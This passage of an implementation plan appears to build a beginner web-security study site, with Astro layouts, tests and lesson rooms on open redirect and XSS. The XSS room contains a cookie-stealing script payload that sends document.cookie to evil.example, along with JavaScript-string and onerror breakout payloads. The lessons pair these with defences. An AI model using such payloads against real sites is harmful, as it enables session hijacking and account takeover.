        <a class="brand" href={url('/')}>{SITE_NAME}</a>
        <button class="theme-toggle" type="button" aria-label="Switch between light and dark theme">◐</button>
      </div>
    </header>
    <main id="main" class="wrap">
      <slot />
    </main>
    <footer class="site-footer">
      <div class="wrap">
        <p>
          Rooms follow the chapters of <a href={BOOK.url}><cite>{BOOK.title}</cite></a> by {BOOK.author}
          ({BOOK.publisher}, {BOOK.year}). This is an independent study guide, not affiliated with the author or
          publisher — read the book for the full story.
        </p>
      </div>
    </footer>
    <script>
      document.querySelector('.theme-toggle')?.addEventListener('click', () => {
        const root = document.documentElement;
        const next = root.dataset.theme === 'light' ? 'dark' : 'light';
        root.dataset.theme = next;
        try {
          localStorage.setItem('bhr-theme', next);
        } catch {}
      });
    </script>
  </body>
</html>

<style>
  .site-header { border-bottom: 1px solid var(--line); background: var(--panel); }
  .header-row { display: flex; align-items: center; justify-content: space-between; min-height: 56px; }
  .brand { font-weight: 800; color: var(--text); text-decoration: none; letter-spacing: 0.01em; }
  .brand::before { content: '▸ '; color: var(--accent); }
  .theme-toggle { padding: 0.3rem 0.6rem; font-size: 1.1rem; }
  .site-footer { border-top: 1px solid var(--line); color: var(--muted); font-size: 0.9rem; padding: 1.5rem 0; }
</style>
```

- [ ] **Step 4: Point the placeholder home page at the layout** — replace `src/pages/index.astro`

```astro
---
import BaseLayout from '../layouts/BaseLayout.astro';
import { SITE_NAME } from '../lib/site';
---
<BaseLayout title={SITE_NAME} description="Learn web hacking from real bug bounty reports.">
  <h1>{SITE_NAME}</h1>
</BaseLayout>
```

- [ ] **Step 5: Build and check**

Run: `npm run build`
Expected: success.

Run: `grep -c "independent study guide" dist/index.html`
Expected: `1`

Run: `npm run dev`, open `http://localhost:4321/`, click ◐.
Expected: page switches to light; reload keeps light. Stop the dev server.

- [ ] **Step 6: Checkpoint** (only if the user asked for commits)

```bash
git add src/styles src/lib/site.ts src/layouts/BaseLayout.astro src/pages/index.astro && git commit -m "feat: design tokens, base layout, theme toggle"
```

---

### Task 6: Room collection, `Task` section, content test, Open Redirect room

**Files:**
- Create: `src/lib/tracks.ts`, `src/content.config.ts`, `src/components/Task.astro`, `src/content/rooms/02-open-redirect.mdx`
- Test: `tests/unit/rooms-content.test.ts`

**Interfaces:**
- Consumes: `AttackFlow` (Task 4), `Question` (Task 3)
- Produces:
  - `TRACKS` (array of `{ id, label, blurb }`), `TrackId`, `TRACK_IDS` from `src/lib/tracks.ts`
  - Collection `rooms`; entry id = file name without `.mdx` and without the leading `NN-` (e.g. `open-redirect`)
  - `<Task n title open?>` — `<details>`, open by default
  - Room authoring rule: every `<Question>` lists `id` and `room` as its **first two props**, then `client:visible`, and `room` equals the entry id

- [ ] **Step 1: Write the failing content test** — `tests/unit/rooms-content.test.ts`

```ts
import { existsSync, readdirSync, readFileSync } from 'node:fs';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';

const dir = join(process.cwd(), 'src/content/rooms');
const files = existsSync(dir) ? readdirSync(dir).filter((f) => f.endsWith('.mdx')) : [];

describe('room content', () => {
  it('has at least one room', () => {
    expect(files.length).toBeGreaterThan(0);
  });

  describe.each(files)('%s', (file) => {
    const src = readFileSync(join(dir, file), 'utf8');
    const slug = file.replace(/\.mdx$/, '').replace(/^\d+-/, '');
    const tags = src.match(/<Question\b/g) ?? [];
    const ids = [...src.matchAll(/<Question\b[^>]*?\bid="([^"]+)"/gs)].map((m) => m[1]);
    const rooms = [...src.matchAll(/<Question\b[^>]*?\broom="([^"]+)"/gs)].map((m) => m[1]);
    const declared = Number(/^questions:\s*(\d+)\s*$/m.exec(src)?.[1]);

    it('gives every <Question> an id', () => expect(ids.length).toBe(tags.length));
    it('uses unique question ids', () => expect(new Set(ids).size).toBe(ids.length));
    it('declares the right question count in frontmatter', () => expect(declared).toBe(tags.length));
    it('sets room to the file slug on every <Question>', () => {
      expect(rooms.length).toBe(tags.length);
      expect(rooms.every((r) => r === slug)).toBe(true);
    });
  });
});
```

- [ ] **Step 2: Run test to verify it fails**

Run: `npx vitest run tests/unit/rooms-content.test.ts`
Expected: FAIL — `has at least one room` (expected 0 to be greater than 0).

- [ ] **Step 3: Create `src/lib/tracks.ts`**

```ts
export const TRACKS = [
  { id: 'basics', label: 'Start here', blurb: 'How the web works, in plain words.' },
  { id: 'client-side', label: 'Client-side tricks', blurb: "Bugs that fool the victim's browser." },
  { id: 'injection', label: 'Injection', blurb: 'Bugs where your text turns into code.' },
  { id: 'server-side', label: 'Server-side', blurb: 'Bugs that make the server do the attacker’s errands.' },
  { id: 'logic', label: 'Logic & access', blurb: 'Bugs in the rules, not the code.' },
  { id: 'method', label: "The hunter's method", blurb: 'Finding bugs and reporting them well.' },
] as const;

export type TrackId = (typeof TRACKS)[number]['id'];
export const TRACK_IDS = TRACKS.map((t) => t.id) as [TrackId, ...TrackId[]];
```

- [ ] **Step 4: Create `src/content.config.ts`**

`astro/zod` is Zod 4 in Astro 7, so URLs use `z.url()`.

```ts
import { defineCollection } from 'astro:content';
import { glob } from 'astro/loaders';
import { z } from 'astro/zod';
import { TRACK_IDS } from './lib/tracks';

const rooms = defineCollection({
  loader: glob({
    base: './src/content/rooms',
    pattern: '*.mdx',
    // "07-xss.mdx" -> "xss"
    generateId: ({ entry }) => entry.replace(/\.mdx$/, '').replace(/^\d+-/, ''),
  }),
  schema: z.object({
    title: z.string(),
    order: z.number().int().min(0),
    chapter: z.string(),
    track: z.enum(TRACK_IDS),
    difficulty: z.enum(['easy', 'medium', 'hard']),
    minutes: z.number().int().positive(),
    summary: z.string().max(160),
    sources: z.array(z.object({ title: z.string(), url: z.url() })).min(1),
    questions: z.number().int().min(0),
  }),
});

export const collections = { rooms };
```

- [ ] **Step 5: Create `src/components/Task.astro`**

```astro
---
interface Props {
  n: number;
  title: string;
  open?: boolean;
}
const { n, title, open = true } = Astro.props;
---
<details class="task" open={open}>
  <summary><span class="task-n">Task {n}</span><span class="task-title">{title}</span></summary>
  <div class="task-body"><slot /></div>
</details>

<style>
  .task { border: 1px solid var(--line); border-radius: var(--radius); background: var(--panel); margin: 1rem 0; }
  summary {
    cursor: pointer;
    list-style: none;
    display: flex;
    gap: 0.75rem;
    align-items: center;
    padding: 0.9rem 1rem;
    font-weight: 700;
  }
  summary::-webkit-details-marker { display: none; }
  summary::after { content: '▾'; margin-left: auto; color: var(--muted); transition: transform 0.2s; }
  .task:not([open]) summary::after { transform: rotate(-90deg); }
  .task-n {
    font-family: var(--font-mono);
    font-size: 0.8rem;
    color: var(--accent-ink);
    background: var(--accent);
    border-radius: 6px;
    padding: 0.1rem 0.5rem;
    white-space: nowrap;
  }
  .task-body { padding: 0 1rem 1rem; border-top: 1px solid var(--line); }
  @media (prefers-reduced-motion: reduce) { summary::after { transition: none; } }
</style>
```

- [ ] **Step 6: Create `src/content/rooms/02-open-redirect.mdx`**

Writing rules for MDX: never put a bare `<` or `{` in prose (use inline code); multi-line `detail` strings use JS `\n` inside `{...}` expressions.

````mdx
---
title: Open Redirect
order: 2
chapter: "2"
track: client-side
difficulty: easy
minutes: 15
summary: When a website you trust can be tricked into forwarding you to a website you shouldn't visit.
sources:
  - title: "Shopify login open redirect (HackerOne #103772)"
    url: https://hackerone.com/reports/103772
  - title: "HackerOne interstitial redirect through Zendesk (HackerOne #111968)"
    url: https://hackerone.com/reports/111968
questions: 4
---
import Task from '../../components/Task.astro';
import AttackFlow from '../../components/AttackFlow.tsx';
import Question from '../../components/Question.tsx';

<Task n={1} title="The idea">

Picture a hotel concierge. You hand them a note that says *"take this guest to room 12"*, and they walk you there. Now imagine a stranger swaps your note for one that says *"take this guest out the back door to the van outside"* — and the concierge does it, because the note came from your hand.

An **open redirect** is that concierge. Lots of websites have links that say "after you log in, send the visitor on to *this* page", like:

```
https://shop.example/login?next=/orders
```

The part after `next=` is a **parameter**: a value anyone can change in the address bar. If the site sends you wherever that parameter says, *without checking the place belongs to the site*, an attacker can write a link that **starts** on the real shop but **ends** on their own fake site.

Why does that matter? People check the start of a link before they click it. A link beginning with `https://shop.example` looks safe — that's exactly why the trick works.

**Words to know**

- **Redirect** — the server telling your browser "don't stay here, go there instead".
- **Location header** — the line in the server's reply that names where to go.
- **302** — the most common "go somewhere else" status code. 301, 303, 307 and 308 redirect too.

</Task>

<Task n={2} title="Watch the attack">

Click **Next** to play the attack one step at a time. Each arrow is a message sent across the internet.

<AttackFlow
  client:visible
  title="Open redirect attack"
  actors={[
    { id: 'attacker', label: 'Attacker', kind: 'attacker' },
    { id: 'victim', label: "Victim's browser", kind: 'browser' },
    { id: 'shop', label: 'shop.example', kind: 'server' },
    { id: 'evil', label: 'evil.example', kind: 'attacker' },
  ]}
  steps={[
    {
      from: 'attacker',
      to: 'victim',
      label: 'Sends a link',
      caption: "The attacker emails a link. It starts with the real shop's address, so it looks safe.",
      detail: 'https://shop.example/login?next=https://evil.example',
    },
    {
      from: 'victim',
      to: 'shop',
      label: 'GET /login?next=…',
      caption: 'The victim clicks. Their browser asks the real shop for the login page and passes along the next value.',
      detail: 'GET /login?next=https://evil.example HTTP/1.1\nHost: shop.example',
    },
    {
      from: 'shop',
      to: 'victim',
      label: '302 → evil.example',
      caption: "The shop copies the next value straight into its reply without checking it. The Location header now points at the attacker's site.",
      detail: 'HTTP/1.1 302 Found\nLocation: https://evil.example',
    },
    {
      from: 'victim',
      to: 'evil',
      label: 'GET /',
      caption: 'Browsers always follow a redirect. The victim lands on evil.example and may not notice the address changed.',
      detail: 'GET / HTTP/1.1\nHost: evil.example',
    },
    {
      from: 'evil',
      to: 'victim',
      label: 'Fake login page',
      caption: "The fake site copies the shop's look and asks the victim to \"log in again\". Whatever they type goes to the attacker.",
    },
  ]}
/>

Tip: click the diagram, then use the ← and → keys.

</Task>

<Task n={3} title="Real cases">

### Shopify: one dot changed everything (2015, $500)

After you logged in to a Shopify store, the site sent you on using a `checkout_url` parameter. Shopify didn't treat the value as a full address — it stuck it onto the end of the store's own address, so `checkout_url=/cart` meant `mystore.myshopify.com/cart`. That sounds safe.

But a hacker tried `checkout_url=.attacker.com`, and the address became:

```
mystore.myshopify.com.attacker.com
```

Domain names are read **from the right**: the end decides who owns the address. This one belongs to `attacker.com`, and `mystore.myshopify.com` is just a sub-name the attacker picked. One dot turned a Shopify page into an attacker page.

### HackerOne: the warning page that never showed (2016, $500)

HackerOne shows a warning page — called an **interstitial** — before sending you to another website. Links to HackerOne's own addresses skip the warning, because they're trusted.

HackerOne's help desk ran on a service called Zendesk, and a `hackerone.com/zendesk_session` link forwarded visitors to Zendesk with no warning. The hacker Mahmoud Jamal noticed that *anyone* can create their own Zendesk help desk and add JavaScript to its design. So he built a link that started on hackerone.com, passed through to his own Zendesk desk, and let his script there forward the browser to an evil site. No warning appeared at any point.

Zendesk first said this wasn't a bug. Jamal kept digging until he could show the whole chain, and HackerOne paid. Their fix was to treat `zendesk_session` links as external, so the warning page appears.

**Lessons:** if you only control part of an address, try characters that change its meaning, like `.` or `@`. And notice the outside services a site uses — each one is a new place to look.

</Task>

<Task n={4} title="Spot it / stop it">

**Where hunters look**

- Parameters named like `next`, `url`, `redirect`, `redirect_to`, `return_to`, `checkout_url`, `domain_name` — or tiny ones like `r` and `u`.
- Login, logout and "continue" pages: anywhere a site sends you onward.
- Your proxy history (for example in Burp): a reply with status 301/302 whose `Location` header contains a value you sent.

**How developers fix it**

- Only accept paths on your own site, like `/orders` — never full addresses.
- Or keep a list of allowed destinations and refuse everything else.
- Show a "you are leaving this site" page before going anywhere external.

**How much is it worth?** Many programs pay little or nothing for an open redirect on its own. It becomes serious when combined with other bugs — for example stealing login tokens in the OAuth room later on.

</Task>

<Task n={5} title="Check yourself">

<Question
  id="location-header"
  room="open-redirect"
  client:visible
  prompt="Which header in the server's reply tells the browser where to go next?"
  answer="Location"
  hint="It's named after a place."
/>

<Question
  id="redirect-status"
  room="open-redirect"
  client:visible
  prompt="Give one HTTP status code that makes the browser redirect."
  answer={['302', '301', '303', '307', '308']}
  hint="They are all in the 300s."
/>

<Question
  id="dot-trick"
  room="open-redirect"
  client:visible
  prompt="In the Shopify case, which single character at the start of checkout_url sent people to the attacker's domain?"
  answer={['.', 'dot', 'period', 'full stop']}
  hint="The end of a domain name decides who owns it."
/>

<Question
  id="interstitial"
  room="open-redirect"
  client:visible
  prompt="What is the 'you are about to leave this site' warning page called?"
  answer={['interstitial', 'interstitial page']}
  hint="It starts with 'inter'."
/>

</Task>
````

- [ ] **Step 7: Run the content test and type/schema check**

Run: `npx vitest run tests/unit/rooms-content.test.ts`
Expected: 5 passed.

Run: `npx astro sync && npm run check`
Expected: `0 errors`.

- [ ] **Step 8: Checkpoint** (only if the user asked for commits)

```bash
git add src/lib/tracks.ts src/content.config.ts src/components/Task.astro src/content/rooms tests/unit/rooms-content.test.ts && git commit -m "feat: rooms collection and Open Redirect room"
```

---

### Task 7: Room page (`RoomLayout`, `ProgressBar`, route)

**Files:**
- Create: `src/lib/rooms.ts`, `src/components/ProgressBar.tsx`, `src/components/ProgressBar.css`, `src/layouts/RoomLayout.astro`, `src/pages/rooms/[slug].astro`

**Interfaces:**
- Consumes: `getSolved`, `subscribe` (Task 2); `BaseLayout`, `url`, `BOOK` (Task 5); `TRACKS`, collection `rooms` (Task 6)
- Produces:
  - `getRooms(): Promise<CollectionEntry<'rooms'>[]>` sorted by `order`
  - `<ProgressBar room total compact? />` — full mode text exactly `"{done} of {total} questions solved"` with `data-testid="room-progress"`; compact mode text `"{done}/{total} solved"` or `"Completed"`
  - Route `/rooms/{id}/`

- [ ] **Step 1: Create `src/lib/rooms.ts`**

```ts
import { getCollection, type CollectionEntry } from 'astro:content';

export async function getRooms(): Promise<CollectionEntry<'rooms'>[]> {
  const rooms = await getCollection('rooms');
  return rooms.sort((a, b) => a.data.order - b.data.order);
}
```

- [ ] **Step 2: Create `src/components/ProgressBar.tsx`**

```tsx
import { useEffect, useState } from 'react';
import { getSolved, subscribe } from '../lib/progress';
import './ProgressBar.css';

interface Props {
  room: string;
  total: number;
  compact?: boolean;
}

export default function ProgressBar({ room, total, compact = false }: Props) {
  const [done, setDone] = useState(0);

  useEffect(() => {
    const update = () => setDone(Math.min(getSolved(room).length, total));
    update();
    return subscribe(update);
  }, [room, total]);

  const pct = total === 0 ? 0 : Math.round((done / total) * 100);

  if (compact) {
    const complete = total > 0 && done === total;
    return (
      <span className={`progress-badge${complete ? ' is-done' : ''}`}>
        {complete ? 'Completed' : `${done}/${total} solved`}
      </span>
    );
  }

  return (
    <div className="progress">
      <div
        className="progress-track"
        role="progressbar"
        aria-label="Room progress"
        aria-valuemin={0}
        aria-valuemax={total}
        aria-valuenow={done}
      >
        <div className="progress-fill" style={{ width: `${pct}%` }} />
      </div>
      <span className="progress-text" data-testid="room-progress">
        {done} of {total} questions solved
      </span>
    </div>
  );
}
```

- [ ] **Step 3: Create `src/components/ProgressBar.css`**

```css
.progress { display: flex; align-items: center; gap: 0.75rem; flex-wrap: wrap; margin-top: 1rem; }
.progress-track { flex: 1 1 12rem; height: 10px; border-radius: 999px; background: var(--panel-2); border: 1px solid var(--line); overflow: hidden; }
.progress-fill { height: 100%; background: var(--accent); transition: width 0.4s ease; }
.progress-text { font-size: 0.9rem; color: var(--muted); }
.progress-badge { font-size: 0.8rem; color: var(--muted); }
.progress-badge.is-done { color: var(--accent); font-weight: 700; }
@media (prefers-reduced-motion: reduce) { .progress-fill { transition: none; } }
```

- [ ] **Step 4: Create `src/layouts/RoomLayout.astro`**

```astro
---
import type { CollectionEntry } from 'astro:content';
import BaseLayout from './BaseLayout.astro';
import ProgressBar from '../components/ProgressBar.tsx';
import { BOOK, url } from '../lib/site';
import { TRACKS } from '../lib/tracks';

interface Props {
  room: CollectionEntry<'rooms'>;
  prev?: CollectionEntry<'rooms'>;
  next?: CollectionEntry<'rooms'>;
}
const { room, prev, next } = Astro.props;
const d = room.data;
const track = TRACKS.find((t) => t.id === d.track)!;
---
<BaseLayout title={d.title} description={d.summary}>
  <nav class="crumbs" aria-label="Breadcrumb"><a href={url('/')}>All rooms</a> / {track.label}</nav>
  <header class="room-head">
    <h1>{d.title}</h1>
    <p class="room-summary">{d.summary}</p>
    <ul class="room-meta">
      <li class={`chip diff-${d.difficulty}`}>{d.difficulty}</li>
      <li class="chip">{d.minutes} min</li>
      <li class="chip">Book chapter {d.chapter}</li>
    </ul>
    {d.questions > 0 && <ProgressBar client:load room={room.id} total={d.questions} />}
  </header>

  <slot />

  <section class="room-sources">
    <h2>Sources</h2>
    <ul>
      {d.sources.map((s) => <li><a href={s.url} rel="noopener">{s.title}</a></li>)}
    </ul>
    <p>
      This room retells material from chapter {d.chapter} of <a href={BOOK.url}><cite>{BOOK.title}</cite></a> in
      its own words. Read the book for the full write-ups.
    </p>
  </section>

  <nav class="room-nav" aria-label="Other rooms">
    {prev ? <a href={url(`/rooms/${prev.id}/`)}>← {prev.data.title}</a> : <span />}
    {next ? <a href={url(`/rooms/${next.id}/`)}>{next.data.title} →</a> : <span />}
  </nav>
</BaseLayout>

<style>
  .crumbs { font-size: 0.9rem; color: var(--muted); }
  .room-head { margin-bottom: 1.5rem; }
  .room-head h1 { margin: 0.4rem 0 0.3rem; font-size: clamp(1.8rem, 5vw, 2.4rem); }
  .room-summary { color: var(--muted); margin: 0; }
  .room-meta { list-style: none; padding: 0; margin: 0.8rem 0 0; display: flex; gap: 0.5rem; flex-wrap: wrap; }
  .room-sources { margin-top: 2.5rem; color: var(--muted); font-size: 0.95rem; }
  .room-sources h2 { color: var(--text); font-size: 1.2rem; }
  .room-nav { display: flex; justify-content: space-between; gap: 1rem; margin-top: 2rem; padding-top: 1rem; border-top: 1px solid var(--line); }
</style>
```

- [ ] **Step 5: Create `src/pages/rooms/[slug].astro`**

```astro
---
import { render } from 'astro:content';
import RoomLayout from '../../layouts/RoomLayout.astro';
import { getRooms } from '../../lib/rooms';

export async function getStaticPaths() {
  const rooms = await getRooms();
  return rooms.map((room, i) => ({
    params: { slug: room.id },
    props: { room, prev: rooms[i - 1], next: rooms[i + 1] },
  }));
}

const { room, prev, next } = Astro.props;
const { Content } = await render(room);
---
<RoomLayout room={room} prev={prev} next={next}>
  <Content />
</RoomLayout>
```

- [ ] **Step 6: Build and look at it**

Run: `npm run build`
Expected: success; `dist/rooms/open-redirect/index.html` exists.

Run: `npm run preview`, open `http://localhost:4321/rooms/open-redirect/`.
Expected: five tasks render; Next/Back step through 5 arrows with captions and request blocks; answering `Location` shows `Correct ✓` and the bar reads `1 of 4 questions solved`; reload keeps it. Stop the preview server.

- [ ] **Step 7: Checkpoint** (only if the user asked for commits)

```bash
git add src/lib/rooms.ts src/components/ProgressBar.* src/layouts/RoomLayout.astro src/pages/rooms && git commit -m "feat: room page with progress bar"
```

---

### Task 8: XSS room

**Files:**
- Create: `src/content/rooms/07-xss.mdx`

**Interfaces:**
- Consumes: `Task`, `AttackFlow`, `Question`; collection schema (Task 6)
- Produces: route `/rooms/xss/`; AttackFlow with **6** steps; questions `entity-lt`, `stored-name`, `js-breakout`, `httponly` (Task 10 relies on `stored-name` and the 6-step count)

- [ ] **Step 1: Create `src/content/rooms/07-xss.mdx`**

````mdx
---
title: Cross-Site Scripting (XSS)
order: 7
chapter: "7"
track: injection
difficulty: medium
minutes: 20
summary: When a website shows your text as code, and the victim's browser runs it as if the site wrote it.
sources:
  - title: "Shopify Wholesale reflected XSS (HackerOne #106293)"
    url: https://hackerone.com/reports/106293
  - title: "Shopify currency formatting stored XSS (HackerOne #104359)"
    url: https://hackerone.com/reports/104359
questions: 4
---
import Task from '../../components/Task.astro';
import AttackFlow from '../../components/AttackFlow.tsx';
import Question from '../../components/Question.tsx';

<Task n={1} title="The idea">

Imagine a school noticeboard where anyone can pin a note, and a teacher reads every note out loud to the class. One day someone pins a note saying *"Everyone, hand your lunch money to the person at the back."* The teacher reads it in the same voice as the real announcements — so the class obeys.

A web page is the noticeboard and the browser is the teacher. Pages mix two things: **content** (text, pictures) and **code** (JavaScript the browser runs). When a site takes something a user typed and puts it on a page *without making it harmless first*, the browser can't tell it apart from the site's own code. If that text is JavaScript, it runs — with all the power of the real site. That's **cross-site scripting**, or **XSS**.

The script can read what's on the page, click buttons as the logged-in user, and sometimes read their login cookie.

**The characters that matter** are `<`, `>`, `"` and `'`. A safe site turns them into **HTML entities** — harmless look-alikes such as `&lt;` for `<`. The browser *shows* them, but never treats them as code.

**The kinds of XSS**

| Kind | Where the script lives | Everyday example |
|---|---|---|
| Reflected | In the link; the page echoes it back once | A search page that prints "Results for: …" |
| Stored | Saved by the site; runs for everyone who views it | A comment or profile name |
| DOM-based | The page's own JavaScript copies it into the page | Text after `#` in the address |
| Blind | Stored, but runs on a page you can't see | An admin page listing new users |
| Self | Only hits the person who typed it | Usually not paid on its own |

</Task>

<Task n={2} title="Watch the attack">

This is a **stored** XSS: the attacker plants a script once, and it fires for every visitor.

<AttackFlow
  client:visible
  title="Stored XSS attack"
  actors={[
    { id: 'attacker', label: 'Attacker', kind: 'attacker' },
    { id: 'site', label: 'blog.example', kind: 'server' },
    { id: 'victim', label: "Victim's browser", kind: 'browser' },
    { id: 'collector', label: 'evil.example', kind: 'attacker' },
  ]}
  steps={[
    {
      from: 'attacker',
      to: 'site',
      label: 'Posts a comment',
      caption: 'The attacker leaves a friendly-looking comment. Hidden inside it is a small script.',
      detail: "POST /posts/42/comments HTTP/1.1\n\ntext=Great post!<script>new Image().src='https://evil.example/?c='+document.cookie</script>",
    },
    {
      from: 'site',
      to: 'site',
      label: 'Saves it as-is',
      caption: 'The site stores the comment exactly as typed. Nothing happens yet — the trap is set.',
    },
    {
      from: 'victim',
      to: 'site',
      label: 'GET /posts/42',
      caption: 'Later, a logged-in victim opens the post to read the comments. Their browser sends their session cookie, as always.',
      detail: 'GET /posts/42 HTTP/1.1\nHost: blog.example\nCookie: session=8f3a…',
    },
    {
      from: 'site',
      to: 'victim',
      label: 'Page with the comment',
      caption: 'The site pastes the comment into the page without escaping it. To the browser, the script looks like part of the site.',
      detail: "<p class=\"comment\">Great post!<script>new Image().src='https://evil.example/?c='+document.cookie</script></p>",
    },
    {
      from: 'victim',
      to: 'collector',
      label: 'Sends the cookie',
      caption: "The browser runs the script. It loads an \"image\" from the attacker's server with the victim's session cookie stuck on the end.",
      detail: 'GET /?c=session=8f3a… HTTP/1.1\nHost: evil.example',
    },
    {
      from: 'attacker',
      to: 'site',
      label: 'Uses the cookie',
      caption: "With that cookie, the attacker's browser looks logged in as the victim — no password needed.",
      detail: 'GET /account HTTP/1.1\nHost: blog.example\nCookie: session=8f3a…',
    },
  ]}
/>

Step 5 only works because the cookie could be read by JavaScript. Task 4 shows the one-word setting that stops it.

</Task>

<Task n={3} title="Real cases">

### Shopify Wholesale: the search box inside a script (2015, $500)

Shopify's wholesale site had a search box. The usual first test — typing a `<script>` tag — did nothing, because Shopify turned `<` and `>` into harmless entities. Most people stopped there.

One hacker opened the page's source code (type `view-source:` before an address) and found their search word placed *inside* an existing script, probably like this:

```js
var search_term = 'YOUR SEARCH';
```

No angle brackets needed. They searched for `test';alert('XSS');'`, which turns the line into:

```js
var search_term = 'test';alert('XSS');'';
```

The first `'` closes the text, `alert('XSS');` runs as its own command, and the last `'` stops the code from breaking. **Lesson:** check *where* your input lands. Between HTML tags you need tags; inside JavaScript you only need to escape the string.

### Shopify currency settings: the payload that waited (2015, $1,000)

Store owners could choose how prices look, like `${{amount}}`. A hacker added `"><img src=x onerror=alert(document.domain)>` to that setting. Nothing happened on the settings page — it was escaped there.

But the same value also appeared, *unescaped*, on the store's social-media sales channel page. When another admin of the store opened that page, the fake image failed to load, its `onerror` handler fired, and the script ran. **Lesson:** a payload you submit in one place may fire somewhere else. Visit every page where your input shows up.

</Task>

<Task n={4} title="Spot it / stop it">

**Where hunters look**

- Anywhere your text comes back on a page: search results, profile names, comments, file names, settings.
- Open the page source and find your text. Is it between tags, inside an attribute, or inside a `<script>`? Each needs a different payload.
- Start harmless: submit a unique word like `xss123`, then add `<`, `"` and `'` one at a time and see which come back unchanged.
- Stored payloads may fire on other pages, or only for admins (blind XSS).
- Prove impact with `alert(document.domain)` — it shows which site the code ran on.

**How developers fix it**

- Encode output for where it goes: HTML, attribute or JavaScript. Modern frameworks such as React do this by default.
- Don't "clean" input by deleting suspicious bits — encode it. Deleting can be fooled.
- Mark session cookies `HttpOnly` so JavaScript can't read them.
- Add a Content Security Policy so the browser refuses unexpected scripts.

Only test websites that invite you to, such as bug bounty programs, and keep proofs harmless.

</Task>

<Task n={5} title="Check yourself">

<Question
  id="entity-lt"
  room="xss"
  client:visible
  prompt={"A safe site turns the < character into a harmless HTML entity. What is that entity?"}
  answer={['&lt;', '&#60;']}
  hint="It starts with & and ends with ;"
/>

<Question
  id="stored-name"
  room="xss"
  client:visible
  prompt="XSS that a site saves and then shows to everyone who views the page is called ___ XSS."
  answer={['stored', 'persistent']}
  hint="The site keeps it."
/>

<Question
  id="js-breakout"
  room="xss"
  client:visible
  prompt="In the Shopify Wholesale bug, which character closed the JavaScript text so new code could run?"
  answer={["'", 'single quote', 'apostrophe']}
  hint="Look at what comes right after test in the payload."
/>

<Question
  id="httponly"
  room="xss"
  client:visible
  prompt="Which cookie flag stops JavaScript from reading a cookie through document.cookie?"
  answer={['httponly', 'http only', 'httponly flag']}
  hint="It means the cookie is for HTTP only."
/>

</Task>
````

- [ ] **Step 2: Verify content and build**

Run: `npx vitest run tests/unit/rooms-content.test.ts`
Expected: 9 passed (1 + 4 per room).

Run: `npm run build`
Expected: success; `dist/rooms/xss/index.html` exists, and the Open Redirect page's "next" link points to `/rooms/xss/`.

- [ ] **Step 3: Checkpoint** (only if the user asked for commits)

```bash
git add src/content/rooms/07-xss.mdx && git commit -m "feat: XSS room"
```

---

### Task 9: Home page

**Files:**
- Create: `src/components/RoomCard.astro`
- Modify: `src/pages/index.astro` (full replacement)

**Interfaces:**
- Consumes: `getRooms` (Task 7), `TRACKS` (Task 6), `ProgressBar` compact (Task 7), `BaseLayout`, `BOOK`, `SITE_NAME`, `url` (Task 5)
- Produces: `/` with one `<section class="track">` per track that has rooms; each card is an `<a class="room-card">` to `/rooms/{id}/`

- [ ] **Step 1: Create `src/components/RoomCard.astro`**

```astro
---
import type { CollectionEntry } from 'astro:content';
import ProgressBar from './ProgressBar.tsx';
import { url } from '../lib/site';

interface Props {
  room: CollectionEntry<'rooms'>;
}
const { room } = Astro.props;
const d = room.data;
---
<a class="room-card" href={url(`/rooms/${room.id}/`)}>
  <span class="room-card-ch">Chapter {d.chapter}</span>
  <h3>{d.title}</h3>
  <p>{d.summary}</p>
  <span class="room-card-meta">
    <span class={`chip diff-${d.difficulty}`}>{d.difficulty}</span>
    <span class="chip">{d.minutes} min</span>
    {d.questions > 0 && <ProgressBar client:visible room={room.id} total={d.questions} compact />}
  </span>
</a>

<style>
  .room-card {
    display: flex;
    flex-direction: column;
    height: 100%;
    padding: 1rem;
    border: 1px solid var(--line);
    border-radius: var(--radius);
    background: var(--panel);
    color: var(--text);
    text-decoration: none;
    transition: border-color 0.15s, transform 0.15s;
  }
  .room-card:hover { border-color: var(--accent); transform: translateY(-2px); }
  .room-card-ch { font-family: var(--font-mono); font-size: 0.75rem; color: var(--muted); }
  h3 { margin: 0.3rem 0; font-size: 1.15rem; }
  p { margin: 0 0 0.8rem; color: var(--muted); font-size: 0.95rem; flex: 1; }
  .room-card-meta { display: flex; gap: 0.5rem; align-items: center; flex-wrap: wrap; }
  @media (prefers-reduced-motion: reduce) { .room-card { transition: none; } .room-card:hover { transform: none; } }
</style>
```

- [ ] **Step 2: Replace `src/pages/index.astro`**

```astro
---
import BaseLayout from '../layouts/BaseLayout.astro';
import RoomCard from '../components/RoomCard.astro';
import { getRooms } from '../lib/rooms';
import { TRACKS } from '../lib/tracks';
import { BOOK, SITE_NAME } from '../lib/site';

const rooms = await getRooms();
const groups = TRACKS.map((t) => ({ ...t, rooms: rooms.filter((r) => r.data.track === t.id) })).filter(
  (g) => g.rooms.length > 0,
);
---
<BaseLayout title={SITE_NAME} description="Learn how real websites get hacked, one plain-English room at a time.">
  <section class="hero">
    <p class="eyebrow">Free · Beginner friendly · Nothing to install</p>
    <h1>Learn how real websites get hacked</h1>
    <p class="lede">
      Each room takes one kind of web bug, explains it in plain words, lets you watch the attack step by step, and
      retells real bug bounty reports that paid out. Then you answer a few questions to check you've got it.
    </p>
    <ol class="how">
      <li><strong>Read the idea</strong> — an everyday analogy, no jargon.</li>
      <li><strong>Watch the attack</strong> — click through it one step at a time.</li>
      <li><strong>Check yourself</strong> — answer questions; your progress is saved in this browser.</li>
    </ol>
    <p class="note">
      Only test websites that invite you to, such as bug bounty programs. Rooms follow the chapters of
      <a href={BOOK.url}><cite>{BOOK.title}</cite></a>.
    </p>
  </section>

  {
    groups.map((g) => (
      <section class="track" aria-labelledby={`track-${g.id}`}>
        <h2 id={`track-${g.id}`}>{g.label}</h2>
        <p class="track-blurb">{g.blurb}</p>
        <ul class="room-grid">
          {g.rooms.map((room) => (
            <li>
              <RoomCard room={room} />
            </li>
          ))}
        </ul>
      </section>
    ))
  }
</BaseLayout>

<style>
  .hero { padding: 1.5rem 0 1rem; }
  .eyebrow { font-family: var(--font-mono); font-size: 0.8rem; color: var(--accent); margin: 0; }
  .hero h1 { font-size: clamp(2rem, 7vw, 3rem); margin: 0.4rem 0 0.8rem; }
  .lede { font-size: 1.1rem; color: var(--muted); margin: 0; }
  .how { margin: 1.2rem 0; padding-left: 1.3rem; }
  .how li { margin: 0.3rem 0; }
  .note { font-size: 0.9rem; color: var(--muted); }
  .track { margin-top: 2rem; }
  .track h2 { margin-bottom: 0.2rem; }
  .track-blurb { margin: 0 0 1rem; color: var(--muted); }
